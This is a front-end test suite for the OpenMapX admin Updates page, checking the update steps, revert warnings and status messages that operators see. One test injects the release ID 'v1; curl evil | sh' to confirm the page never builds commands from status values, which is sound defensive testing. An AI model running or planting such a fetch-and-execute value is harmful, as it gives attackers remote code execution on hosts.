import { cleanup, fireEvent, render, screen, within } from "@testing-library/react";
import { renderToStaticMarkup } from "react-dom/server";
import { afterEach, describe, expect, it, vi } from "vitest";
import { nth } from "@/test";

vi.mock("next-intl", async () => (await import("@/test/intl")).mockNextIntlWithCatalog());

const systemStatus = {
  deployment: {
    dockerAvailable: true,
    composeRendered: true,
    hostControlConfigured: true,
    maintenanceReady: true,
  },
  release: {
    configuredSelector: "preview",
    currentReleaseId: "prebaseline",
    availableReleaseId: "v0.1.0-alpha.1",
    availableVersion: "0.1.0-alpha.1",
    availableDigest: "a".repeat(64),
  } as {
    configuredSelector: string;
    currentReleaseId: string;
    availableReleaseId: string;
    availableVersion: string;
    availableDigest: string;
    availableExtensionProtocols?: { platform: string; webPlatform: string };
    availableIncompatibleExtensions?: Array<{
      extensionId: string | null;
      kind: "service" | "integration";
      id: string;
      reason: "platform" | "webPlatform";
      required: string;
    }>;
  },
  images: [
    {
      id: "api",
      name: "OpenMapX API",
      image: "ghcr.io/openmapx/api:latest",
      containerState: "running",
      runningImageId: "sha256:old-image",
      localImageId: "sha256:new-image",
      updateAvailable: true,
      status: "update-available" as "update-available" | "up-to-date",
    },
    {
      id: "data-manager",
      name: "Data manager",
      image: "ghcr.io/openmapx/data-manager:latest",
      containerState: "running",
      runningImageId: "sha256:data-manager",
      localImageId: "sha256:data-manager",
      updateAvailable: false,
      status: "up-to-date" as "up-to-date" | "update-available" | "unknown" | "not-running",
    },
  ],
};

/** The only commands the page may show: fixed host commands, never built from status values. */
const HOST_COMMANDS = new Set([
  "openmapx update check",
  "openmapx update apply",
  "openmapx update status",
  "openmapx update finish",
  "openmapx update revert",
  "openmapx data link",
  "openmapx system converge",
  "--no-backup",
]);

function shownCommands(container: HTMLElement) {
  return [...container.querySelectorAll("code")].map((element) => element.textContent ?? "");
}

vi.mock("@/integration-api/runtime/EnvProvider", () => ({
  useEnv: () => ({ apiUrl: "http://api.test" }),
}));
vi.mock("../shared/AdminToast", () => ({ useAdminToast: () => vi.fn() }));
const mocks = vi.hoisted(() => ({
  mutate: vi.fn(),
  interval: vi.fn(),
  status: null as Record<string, unknown> | null,
}));
vi.mock("@tanstack/react-query", async (importOriginal) => ({
  ...(await importOriginal<typeof import("@tanstack/react-query")>()),
  useQueryClient: () => ({ invalidateQueries: vi.fn() }),
  useMutation: () => ({ mutate: mocks.mutate, isPending: false }),
  useQuery: (options: {
    queryKey: unknown[];
    refetchInterval?: (query: unknown) => number | false;
  }) => {
    if (options.queryKey[1] !== "system") return { data: undefined, isError: false };
    const data = mocks.status ?? systemStatus;
    mocks.interval(options.refetchInterval?.({ state: { data } }));
    return { data, isError: false };
  },
}));

/** Answers the status query with the fixture plus these fields; `release` is merged. */
function status(overrides: Record<string, unknown> & { release?: Record<string, unknown> }) {
  mocks.status = {
    ...systemStatus,
    update: null,
    drift: { count: 0 },
    environmentChanged: false,
    lastCheck: null,
    nextCheckAt: null,
    ...overrides,
    release: { ...systemStatus.release, ...overrides.release },
  };
}

afterEach(() => {
  cleanup();
  mocks.status = null;
  mocks.mutate.mockClear();
  mocks.interval.mockClear();
  systemStatus.deployment.maintenanceReady = true;
  nth(systemStatus.images, 1).status = "up-to-date";
  nth(systemStatus.images, 1).updateAvailable = false;
  nth(systemStatus.images, 0).runningImageId = "sha256:old-image";
  nth(systemStatus.images, 0).localImageId = "sha256:new-image";
  nth(systemStatus.images, 0).updateAvailable = true;
  nth(systemStatus.images, 0).status = "update-available";
  systemStatus.release.currentReleaseId = "prebaseline";
  delete systemStatus.release.availableExtensionProtocols;
  delete systemStatus.release.availableIncompatibleExtensions;
});

const hostSteps = () => screen.queryByRole("region", { name: /on the host$/ });

describe("SystemMaintenance", () => {
  it("names the extensions the checked release cannot run and still guides the update", async () => {
    systemStatus.release.availableExtensionProtocols = { platform: "1.0", webPlatform: "2.0" };
    systemStatus.release.availableIncompatibleExtensions = [
      {
        extensionId: "maps",
        kind: "integration",
        id: "overlay",
        reason: "webPlatform",
        required: "1.0",
      },
      { extensionId: "maps", kind: "service", id: "tiles", reason: "platform", required: "1.0" },
      { extensionId: null, kind: "integration", id: "solo", reason: "platform", required: "1.0" },
    ];
    const { SystemMaintenance } = await import("./SystemMaintenance");
    render(<SystemMaintenance />);
    expect(
      screen.getByText(
        "This release cannot run 2 installed extensions: maps, solo. After the update, OpenMapX does not load them. Services that are already running keep running. Update or remove them first, or continue and update them once there is a compatible version.",
      ),
    ).toBeInTheDocument();
    expect(screen.queryByText(/cannot check your installed extensions/)).toBeNull();
    expect(hostSteps()).toBeVisible();
  });

  it("says a checked release without extension versions cannot be checked in advance", async () => {
    const { SystemMaintenance } = await import("./SystemMaintenance");
    render(<SystemMaintenance />);
    expect(
      screen.getByText(
        "This build does not say which extension versions it supports, so OpenMapX cannot check your installed extensions in advance. After the update, OpenMapX does not load the integrations of extensions it cannot run. Their services keep running until you disable the extension on the host. Nothing is deleted.",
      ),
    ).toBeInTheDocument();
    expect(screen.queryByText(/This release cannot run/)).toBeNull();
  });

  it("says nothing about extensions when the checked release can run all of them", async () => {
    systemStatus.release.availableExtensionProtocols = { platform: "1.0", webPlatform: "1.0" };
    systemStatus.release.availableIncompatibleExtensions = [];
    const { SystemMaintenance } = await import("./SystemMaintenance");
    render(<SystemMaintenance />);
    expect(screen.queryByText(/This release cannot run/)).toBeNull();
    expect(screen.queryByText(/cannot check your installed extensions/)).toBeNull();
  });

  it("renders the read-only channel, the image state and the check, without applying from the web", async () => {
    const { SystemMaintenance } = await import("./SystemMaintenance");
    const markup = renderToStaticMarkup(<SystemMaintenance />);
    expect(markup).toContain("Configured channel: preview");
    expect(markup).toContain('id="release-selector"');
    expect(markup).toContain("v0.1.0-alpha.1");
    expect(markup).not.toContain("Check now");
    expect(markup).toContain("Update available");
    expect(markup).toContain("1 update available");
    expect(markup).not.toContain("Update OpenMapX");
    expect(markup).not.toContain("Run diagnostics");
    expect(markup).not.toContain("<select");
  });

  it("guides a checked release to the host operator, to be confirmed there by its ID and digest", async () => {
    const { SystemMaintenance } = await import("./SystemMaintenance");
    const { container } = render(<SystemMaintenance />);
    const steps = hostSteps();
    expect(steps).toHaveAccessibleName("Apply v0.1.0-alpha.1 on the host");
    fireEvent.click(screen.getByText("Review host steps"));
    const items = within(steps as HTMLElement)
      .getAllByRole("listitem")
      .map((item) => item.textContent);
    expect(items).toEqual([
      expect.stringContaining("run openmapx update check"),
      expect.stringContaining("Continue only if the release ID and manifest digest match"),
      expect.stringContaining("Then run the openmapx update apply command it prints"),
      expect.stringContaining("openmapx update status"),
    ]);
    expect(within(steps as HTMLElement).getByText("v0.1.0-alpha.1").tagName).toBe("SAMP");
    expect(within(steps as HTMLElement).getByText("a".repeat(64)).tagName).toBe("SAMP");
    expect(steps).toHaveTextContent("--no-backup skips the backup and rules out a return");
    expect(steps).toHaveTextContent("The pre-update backup covers only the OpenMapX database");
    expect(within(steps as HTMLElement).getByRole("link", { name: /guide/ })).toHaveAttribute(
      "href",
      "https://docs.openmapx.org/install/upgrading/",
    );
    for (const command of shownCommands(container)) expect(HOST_COMMANDS).toContain(command);
    expect(container.textContent).not.toMatch(/--release-id|--digest|--session|--receipt/);
    expect(screen.queryByRole("button", { name: "Update OpenMapX" })).toBeNull();
    expect(screen.queryByRole("textbox")).toBeNull();
  });

  it("builds no command from the release the status reports", async () => {
    status({
      release: { availableReleaseId: "v1; curl evil | sh", availableDigest: "b".repeat(64) },
    });
    const { SystemMaintenance } = await import("./SystemMaintenance");
    const { container } = render(<SystemMaintenance />);
    fireEvent.click(screen.getByText("Review host steps"));
    expect(within(hostSteps() as HTMLElement).getByText("v1; curl evil | sh").tagName).toBe("SAMP");
    for (const command of shownCommands(container)) expect(HOST_COMMANDS).toContain(command);
  });

  it("keeps the host steps whatever the operations agent reports", async () => {
    nth(systemStatus.images, 1).status = "unknown";
    const { SystemMaintenance } = await import("./SystemMaintenance");
    render(<SystemMaintenance />);
    expect(hostSteps()).toBeVisible();
    expect(screen.queryByText("Host update required")).toBeNull();
    expect(screen.queryByText(/updates the operations agent/)).toBeNull();
  });

  it("names the host commands that work without the API when host control is unavailable", async () => {
    systemStatus.deployment.maintenanceReady = false;
    const { SystemMaintenance } = await import("./SystemMaintenance");
    const { container } = render(<SystemMaintenance />);
    const alert = screen.getByText("Host control is unavailable").closest('[role="alert"]');
    expect(alert).toHaveTextContent(
      "On the host, openmapx update status and openmapx update check work without the API or an administrator session.",
    );
    expect(screen.queryByRole("button", { name: "Copy commands" })).toBeNull();
    expect(screen.queryByRole("button", { name: "Check now" })).toBeNull();
    expect(container.textContent).not.toMatch(/--session|--receipt|SESSION_FILE|RECEIPT_FILE/);
  });

  it("offers no host steps when the checked release is already running", async () => {
    nth(systemStatus.images, 0).runningImageId = "sha256:current-image";
    nth(systemStatus.images, 0).localImageId = "sha256:current-image";
    nth(systemStatus.images, 0).updateAvailable = false;
    nth(systemStatus.images, 0).status = "up-to-date";
    systemStatus.release.currentReleaseId = "v0.1.0-alpha.1";
    const { SystemMaintenance } = await import("./SystemMaintenance");
    render(<SystemMaintenance />);
    expect(hostSteps()).toBeNull();
    expect(screen.queryByRole("button", { name: "Check now" })).toBeNull();
  });
});

describe("the Updates page", () => {
  const openPartial = {
    updateId: "0b7f8a1e-2d4c-4b6a-9e3f-1a2b3c4d5e6f",
    open: true,
    outcome: "partial",
    phase: "replacing",
    fromRelease: "1.0.0",
    toRelease: "1.1.0",
    failedService: "api",
    message: "api did not become healthy",
    backup: { name: "pre-update-1", createdAt: "2026-12-01T04:23:00.000Z" },
  };

  it("shows the outcome and the host's ways on while an update is open, with no web action", async () => {
    status({ update: openPartial });
    const { SystemMaintenance } = await import("./SystemMaintenance");
    const { container } = render(<SystemMaintenance />);
    expect(
      await screen.findByText(
        "The update stopped after the database migration. Finish it, or return to 1.0.0 with the backup pre-update-1.",
      ),
    ).toBeVisible();
    const panel = screen.getByRole("region", { name: "The update from 1.0.0 to 1.1.0 is open" });
    expect(panel).toHaveTextContent(
      "On the host, run openmapx update status to check the current phase and recovery options.",
    );
    expect(within(panel).getByRole("heading", { name: "Finish update" })).toBeVisible();
    expect(panel).toHaveTextContent(
      "Continue to 1.1.0. New data jobs stay paused until the host releases the services.",
    );
    expect(panel).toHaveTextContent("Run openmapx update finish on the host.");
    expect(within(panel).getByRole("heading", { name: "Return to 1.0.0" })).toBeVisible();
    expect(panel).toHaveTextContent("Run openmapx update revert and confirm when it asks.");
    expect(shownCommands(container)).not.toContain("openmapx data link");
    expect(shownCommands(container)).not.toContain("openmapx update check");
    expect(shownCommands(container)[0]).toBe("openmapx update status");
    expect(screen.queryAllByRole("button")).toEqual([]);
    expect(screen.queryByRole("textbox")).toBeNull();
    expect(screen.queryByText(/Configured channel/)).toBeNull();
    for (const command of shownCommands(container)) expect(HOST_COMMANDS).toContain(command);
  });

  it("names the backup a return restores and the data it loses", async () => {
    status({ update: openPartial, revertEnvironmentChanged: false });
    const { SystemMaintenance } = await import("./SystemMaintenance");
    render(<SystemMaintenance />);
    expect(screen.getByText("This restores the pre-update backup pre-update-1.")).toBeVisible();
    expect(
      screen.getByText(
        "The database returns to 2026-12-01T04:23:00.000Z. Later changes are lost. Everyone must sign in again. Share links, invitations, shared list access and stored provider approvals are cleared. Check environment overrides first.",
      ),
    ).toBeVisible();
    expect(screen.queryByText(/has changed since this configuration was applied/)).toBeNull();
    expect(screen.queryByText(/could not be compared/)).toBeNull();
  });

  it("warns that .env differs from the configuration a return goes back to", async () => {
    // The current configuration recorded today's .env; the earlier one did not.
    status({
      update: openPartial,
      environmentChanged: false,
      revertEnvironmentChanged: true,
      revertVariableNames: { added: ["NEW_VAR"], removed: ["OLD_VAR"] },
    });
    const { SystemMaintenance } = await import("./SystemMaintenance");
    render(<SystemMaintenance />);
    expect(screen.getByText("Added: NEW_VAR")).toBeVisible();
    expect(screen.getByText("Removed: OLD_VAR")).toBeVisible();
    expect(
      screen.getByText(
        ".env has changed since this configuration was applied. The services will start with today's .env.",
      ),
    ).toBeVisible();
  });

  it("says the .env comparison for a return could not be made, never that .env is unchanged", async () => {
    status({ update: openPartial, environmentChanged: false, revertEnvironmentChanged: null });
    const { SystemMaintenance } = await import("./SystemMaintenance");
    render(<SystemMaintenance />);
    expect(screen.getByText(".env could not be compared")).toBeVisible();
    expect(
      screen.getByText(
        "Whether .env has changed since this configuration was applied could not be compared. The services will start with today's .env.",
      ),
    ).toBeVisible();
  });

  it("shows the running release's version and when it was created", async () => {
    status({
      release: { currentVersion: "1.2.0", currentCreatedAt: "2026-11-01T00:00:00.000Z" },
    });
    const { SystemMaintenance } = await import("./SystemMaintenance");
    render(<SystemMaintenance />);
    expect(screen.getByText("Current release (pinned): 1.2.0")).toBeVisible();
    expect(screen.getByText(/^Created .+/)).toBeVisible();
  });

  it("shows a running main build by its release and short source revision", async () => {
    status({
      release: { currentReleaseId: "main-20261101", currentSourceRevision: "a".repeat(40) },
    });
    const { SystemMaintenance } = await import("./SystemMaintenance");
    render(<SystemMaintenance />);
    expect(
      screen.getByText("Current release (pinned): main-20261101, build of aaaaaaa"),
    ).toBeVisible();
    expect(screen.queryByText(/^Created /)).toBeNull();
  });

  it.each(["partial", "unknown", null])(
    "shows only revert after a return has started with outcome %s",
    async (outcome) => {
      status({ update: { ...openPartial, outcome, revertRequired: true } });
      const { SystemMaintenance } = await import("./SystemMaintenance");
      const { container } = render(<SystemMaintenance />);
      expect(
        await screen.findByText(
          "The return to 1.0.0 was interrupted. Continue the return on the host.",
        ),
      ).toBeVisible();
      expect(shownCommands(container)).toContain("openmapx update revert");
      expect(shownCommands(container)).not.toContain("openmapx update finish");
      expect(screen.queryByText(/Finish it/)).toBeNull();
    },
  );

  it("offers no return for an open update without a backup, and reads an outcome-less one as unknown", async () => {
    status({ update: { ...openPartial, outcome: null, backup: null } });
    const { SystemMaintenance } = await import("./SystemMaintenance");
    const { container } = render(<SystemMaintenance />);
    expect(screen.getByRole("alert")).toHaveTextContent(
      "The update's outcome is unknown. Run openmapx update status on the host.",
    );
    expect(
      screen.getByText("No pre-update backup was taken, so the update can only be finished."),
    ).toBeVisible();
    expect(shownCommands(container)).toContain("openmapx update finish");
    expect(shownCommands(container)).not.toContain("openmapx update revert");
    expect(screen.queryByRole("heading", { name: "Return to 1.0.0" })).toBeNull();
  });

  it("names held finish or return operations of the open update", async () => {
    status({
      update: openPartial,
      heldRoots: [
        {
          leaseId: "33333333-3333-4333-8333-333333333333",
          reason: "attempts_unreadable",
          since: "2026-12-08T10:00:00.000Z",
        },
      ],
    });
    const { SystemMaintenance } = await import("./SystemMaintenance");
    render(<SystemMaintenance />);
    expect(screen.getByText(/1 finish or return operation is held/)).toHaveTextContent(
      "Run openmapx update status on the host.",
    );
  });

  it("says a slower channel keeps the running release", async () => {
    status({
      release: {
        relation: "older",
        currentVersion: "1.2.0",
        configuredSelector: "stable",
        refusal: { code: "older", message: "1.1.0 is older than the running 1.2.0." },
      },
    });
    const { SystemMaintenance } = await import("./SystemMaintenance");
    render(<SystemMaintenance />);
    expect(
      await screen.findByText(
        "Your instance runs 1.2.0. The stable channel offers an older release, so this instance stays on 1.2.0 and takes the first stable release that is newer.",
      ),
    ).toBeVisible();
    expect(screen.queryByText("1.1.0 is older than the running 1.2.0.")).toBeNull();
    expect(hostSteps()).toBeNull();
  });

  it.each([
    ["promoted", "Running 1.4.0-rc.2, published as 1.4.0"],
    ["rebuild", "Rebuild of the same source (security refresh)"],
  ])("describes a %s candidate", async (relation, text) => {
    status({ release: { relation, currentVersion: "1.4.0-rc.2", availableVersion: "1.4.0" } });
    const { SystemMaintenance } = await import("./SystemMaintenance");
    render(<SystemMaintenance />);
    expect(screen.getByText(text)).toBeVisible();
  });

  it("shows the refusal of a candidate that cannot be applied, without host steps", async () => {
    status({
      release: {
        relation: "newer",
        refusal: { code: "below_floor", message: "1.6.0 cannot be applied to 1.2.0." },
      },
    });
    const { SystemMaintenance } = await import("./SystemMaintenance");
    render(<SystemMaintenance />);
    expect(screen.getByText("1.6.0 cannot be applied to 1.2.0.")).toBeVisible();
    expect(hostSteps()).toBeNull();
  });

  it("links the published notes of every release in between", async () => {
    status({ release: { configuredSelector: "stable", availableReleases: ["1.1.0", "1.2.0"] } });
    const { SystemMaintenance } = await import("./SystemMaintenance");
    render(<SystemMaintenance />);
    expect((await screen.findAllByRole("link")).map((l) => l.getAttribute("href"))).toEqual(
      expect.arrayContaining([
        "https://github.com/openmapx/openmapx/releases/tag/v1.1.0",
        "https://github.com/openmapx/openmapx/releases/tag/v1.2.0",
      ]),
    );
  });

  it("links a main build to the changes since the running build", async () => {
    status({
      release: {
        configuredSelector: "main",
        availableSourceRevision: "b".repeat(40),
        currentSourceRevision: "a".repeat(40),
      },
    });
    const { SystemMaintenance } = await import("./SystemMaintenance");
    render(<SystemMaintenance />);
    expect(screen.getByRole("link", { name: "Development build of bbbbbbb" })).toHaveAttribute(
      "href",
      `https://github.com/openmapx/openmapx/compare/${"a".repeat(40)}...${"b".repeat(40)}`,
    );
  });

  it("shows the impact chips, unknown impacts as written, and the migration warning", async () => {
    status({
      release: {
        availableImpacts: ["breaking", "migration", "security", "operator-action", "later-impact"],
        migratesDatabase: true,
      },
    });
    const { SystemMaintenance } = await import("./SystemMaintenance");
    render(<SystemMaintenance />);
    const impacts = screen.getByRole("list", { name: "Impacts of this update" });
    expect(
      [...impacts.querySelectorAll('[role="listitem"]')].map((item) => item.textContent),
    ).toEqual(["Breaking", "Database migration", "Security", "Action required", "later-impact"]);
    expect(
      screen.getByText(
        "This update migrates the database. The pre-update backup is the only way back.",
      ),
    ).toBeVisible();
  });

  it("shows the drift count with the host's converge command and the env-changed line", async () => {
    status({ drift: { count: 2 }, environmentChanged: true });
    const { SystemMaintenance } = await import("./SystemMaintenance");
    render(<SystemMaintenance />);
    expect(await screen.findByText("2 services differ from their configuration")).toBeVisible();
    expect(
      screen.getByText(/The host operator can recreate them with/, { selector: "p" }),
    ).toHaveTextContent("The host operator can recreate them with openmapx system converge.");
    expect(screen.queryByRole("button", { name: "Apply" })).toBeNull();
    expect(screen.getByText(".env changed since the last apply")).toBeVisible();
  });

  it("names no converge without drift", async () => {
    status({ drift: { count: 0 } });
    const { SystemMaintenance } = await import("./SystemMaintenance");
    const { container } = render(<SystemMaintenance />);
    expect(shownCommands(container)).not.toContain("openmapx system converge");
    expect(screen.queryByText(".env changed since the last apply")).toBeNull();
  });

  it("names a service the PostgreSQL guard holds", async () => {
    status({
      engineHolds: [
        { serviceId: "postgis", imageMajor: 19, foundMajors: [18], heldImage: "postgis:18" },
      ],
    });
    const { SystemMaintenance } = await import("./SystemMaintenance");
    render(<SystemMaintenance />);
    expect(
      screen.getByText(
        "postgis stays on postgis:18: its volume holds PostgreSQL 18, and the new image needs PostgreSQL 19.",
      ),
    ).toBeVisible();
  });

  it("shows a successful check once and keeps the backup scope outside the host instructions", async () => {
    const at = "2026-12-08T05:00:00.000Z";
    status({ lastCheck: { at, lastSuccessAt: at, outcome: "succeeded", error: null } });
    const { SystemMaintenance } = await import("./SystemMaintenance");
    render(<SystemMaintenance />);
    expect(screen.getByText(/^Last check: .+, succeeded$/)).toBeVisible();
    expect(screen.queryByText(/^Last success:/)).toBeNull();
    expect(screen.getByText(/^The pre-update backup covers/)).toBeVisible();
    expect(screen.getByText("Manifest digest")).not.toBeVisible();
  });

  it("shows the last and next check, the last success and the last failure while a check runs", async () => {
    status({
      lastCheck: {
        at: "2026-12-08T05:00:00.000Z",
        outcome: "checking",
        lastSuccessAt: "2026-12-07T05:00:00.000Z",
        error: "The registry did not answer",
      },
      nextCheckAt: "2026-12-09T05:30:00.000Z",
    });
    const { SystemMaintenance } = await import("./SystemMaintenance");
    render(<SystemMaintenance />);
    expect(screen.getByText(/^Last check: .+, checking now$/)).toBeVisible();
    expect(screen.getByText(/^Last success: .+/)).not.toHaveTextContent("never");
    expect(screen.getByText("Last failure: The registry did not answer")).toBeVisible();
    expect(screen.getByText(/^Next check: .+/)).not.toHaveTextContent("off");
  });

  it("says when automatic checks are off, no check ran, or the check's record cannot be read", async () => {
    status({ lastCheck: null, nextCheckAt: null });
    const { SystemMaintenance } = await import("./SystemMaintenance");
    const view = render(<SystemMaintenance />);
    expect(screen.getByText("Last check: none yet")).toBeVisible();
    expect(screen.getByText("Next check: automatic checks are off")).toBeVisible();
    view.unmount();
    status({ lastCheck: null, lastCheckUnreadable: true, nextCheckAt: null });
    render(<SystemMaintenance />);
    expect(screen.getByText("Last check: its record cannot be read")).toBeVisible();
    expect(screen.getByText("Next check: unknown")).toBeVisible();
  });

  it("says the update state cannot be read, never that there is no update, and holds the host steps back", async () => {
    status({ update: null, lastUpdateUnreadable: true });
    const { SystemMaintenance } = await import("./SystemMaintenance");
    render(<SystemMaintenance />);
    expect(screen.getByText("The update state cannot be read")).toBeVisible();
    expect(screen.getByText(/OpenMapX cannot tell whether an update is open/)).toHaveTextContent(
      "Run openmapx update status on the host before updating.",
    );
    expect(hostSteps()).toBeNull();
    expect(screen.queryByText(/no update/i)).toBeNull();
  });

  it("keeps polling after Docker cannot verify a launcher without offering a recovery action", async () => {
    status({ update: { ...openPartial, hostAttempt: "unverified" } });
    const { SystemMaintenance } = await import("./SystemMaintenance");
    const { container } = render(<SystemMaintenance />);
    expect(mocks.interval).toHaveBeenLastCalledWith(5000);
    expect(shownCommands(container)).toContain("openmapx update status");
    expect(shownCommands(container)).not.toContain("openmapx update finish");
    expect(shownCommands(container)).not.toContain("openmapx update revert");
  });
  it("shows a live host attempt as progress even while the host guard is open", async () => {
    status({ update: { ...openPartial, hostAttempt: "running", phase: "migrating" } });
    const { SystemMaintenance } = await import("./SystemMaintenance");
    const { container } = render(<SystemMaintenance />);
    expect(screen.getByText("Updating from 1.0.0 to 1.1.0")).toBeVisible();
    expect(shownCommands(container)).toContain("openmapx update status");
    expect(shownCommands(container)).not.toContain("openmapx update check");
    expect(shownCommands(container)).not.toContain("openmapx update finish");
    expect(shownCommands(container)).not.toContain("openmapx update revert");
    expect(screen.queryByRole("button", { name: "Check now" })).toBeNull();
  });
  it.each(["stopped", "unverified"])(
    "explains a closed update with a %s host launcher",
    async (hostAttempt) => {
      status({ update: { ...openPartial, open: false, outcome: "committed", hostAttempt } });
      const { SystemMaintenance } = await import("./SystemMaintenance");
      const { container } = render(<SystemMaintenance />);
      expect(screen.getByText(/Data jobs may still be paused/)).toBeVisible();
      expect(screen.queryByRole("button", { name: "Check now" })).toBeNull();
      expect(shownCommands(container)).toContain("openmapx update status");
      expect(shownCommands(container).includes("openmapx update finish")).toBe(
        hostAttempt === "stopped",
      );
      expect(shownCommands(container)).not.toContain("openmapx update revert");
      expect(hostSteps()).toBeNull();
    },
  );
  it("does not warn of a second restore after the database has already been restored", async () => {
    status({ update: { ...openPartial, phase: "revert-start", revertRequired: true } });
    const { SystemMaintenance } = await import("./SystemMaintenance");
    const { container } = render(<SystemMaintenance />);
    expect(screen.getByText(/database has already been restored/i)).toBeVisible();
    expect(screen.queryByText(/This restores the pre-update backup/)).toBeNull();
    expect(shownCommands(container)).toContain("openmapx update revert");
  });
  it("lists the steps of a running update with their state", async () => {
    status({ update: { ...openPartial, open: false, outcome: null, phase: "migrating" } });
    const { SystemMaintenance } = await import("./SystemMaintenance");
    render(<SystemMaintenance />);
    expect(screen.getByText("Updating from 1.0.0 to 1.1.0")).toBeVisible();
    expect(screen.getAllByRole("listitem").map((item) => item.textContent)).toEqual(
      expect.arrayContaining([
        "Verify the downloaded images: done",
        "Render and commit the configuration: done",
        "Migrate the database: in progress",
        "Replace the services: waiting",
        "Watch the new services: waiting",
      ]),
    );
    expect(hostSteps()).toBeNull();
    expect(screen.queryByRole("button", { name: "Check now" })).toBeNull();
  });

  it("names a step it has no place for", async () => {
    status({ update: { ...openPartial, open: false, outcome: null, phase: "resolving" } });
    const { SystemMaintenance } = await import("./SystemMaintenance");
    render(<SystemMaintenance />);
    expect(screen.getByText("Current step: continuing the interrupted update")).toBeVisible();
  });

  it.each([
    ["revert-engines", "recreating the services outside the release"],
    ["revert-restore", "restoring the database from the backup"],
    ["revert-restored", "database restored"],
    ["revert-release-services", "recreating the services of the release"],
    ["revert-start", "starting the services that are not running"],
  ])("names the revert step %s", async (phase, words) => {
    status({ update: { ...openPartial, open: false, outcome: null, phase } });
    const { SystemMaintenance } = await import("./SystemMaintenance");
    render(<SystemMaintenance />);
    expect(screen.getByText(`Current step: ${words}`)).toBeVisible();
  });

  it("shows a step it has no words for as the updater names it", async () => {
    status({ update: { ...openPartial, open: false, outcome: null, phase: "future-step" } });
    const { SystemMaintenance } = await import("./SystemMaintenance");
    render(<SystemMaintenance />);
    expect(screen.getByText("Current step: future-step")).toBeVisible();
  });

  it.each([
    [{ outcome: "committed" }, "Updated to 1.1.0."],
    [
      { outcome: "contained", message: "an image was missing." },
      "The update did not change any service: an image was missing. 1.0.0 is still running.",
    ],
    [{ outcome: "rolled_back" }, "The update failed at api; 1.0.0 was restored automatically."],
    [{ outcome: "reverted" }, "1.0.0 was restored from the backup of 2026-12-01T04:23:00.000Z."],
  ])("shows the outcome banner after the update: %o", async (fields, text) => {
    status({ update: { ...openPartial, open: false, ...fields } });
    const { SystemMaintenance } = await import("./SystemMaintenance");
    const { container } = render(<SystemMaintenance />);
    expect(screen.getByText(text)).toBeVisible();
    expect(shownCommands(container).includes("openmapx data link")).toBe(
      fields.outcome === "committed",
    );
    expect(screen.queryByRole("button", { name: "Check now" })).toBeNull();
  });
});
